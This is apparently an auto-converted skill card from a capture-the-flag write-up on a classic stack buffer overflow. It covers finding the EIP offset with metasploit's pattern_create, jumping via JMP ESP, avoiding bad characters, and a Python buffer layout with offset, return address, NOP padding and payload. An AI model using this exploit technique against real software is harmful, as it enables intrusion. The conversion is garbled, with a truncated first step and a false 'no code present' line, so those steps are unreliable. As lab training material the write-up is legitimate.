---
id: challenge-buffer-overflow-guide-2-general-steps-5327d0
name: Buffer Overflow Guide 2 - General steps
description: Finding the offset of the EIP register when we overflow. We will overflow this with an instruction that will jump to the stack pointer (by finding other instances of JMP ESP in the code or referenced libraries, and then setting EIP to one of these addresses). At the stack pointer, past NOP padding, will be our payload code. As part of this premise, we will work out which characters get malformed in the overwriting process, so called bad chars, and then ensure our payload and the address of the JMP ESP we try to find do not contain these characters.
category: pwn
triggers: [buffer overflow guide 2, buffer_overflow, unknown, buffer, overflow, guide, general, steps]
tools: [python, strings, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: chrispritchard-ctf-writeups-a074d2503242
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Buffer Overflow Guide 2 - General steps

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-a074d2503242.json` (`TECH-04E2C7DBF5C2226F`)
**Source validation:** `imported`

## When to use

- Buffer Overflow Guide 2
- buffer_overflow
- Unknown

## Steps

### 1. Recognize General steps

_create.rb from the metasploit framework (find / -name pattern_create.rb 2>/dev/null), and run it like so (using path from THM attackbox): /opt/metasploit-framework-5101/tools/exploit/pattern_create.rb -l 2400 (assuming a fail length of somewhere around 2400). Generally take approx (say last from fuzz script) and add 400.

### 2. General steps

Apply the documented general steps technique with challenge-specific parameters and inspect the result. Documented artifact: prefix = "OVERFLOW1 " offset = 1978 overflow = "A" * offset retn = "\xAF\x11\x50\x62" padding = "\x90" * 16 payload = buf postfix = "" buffer = prefix + overflow + retn + padding + payload + postfix

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
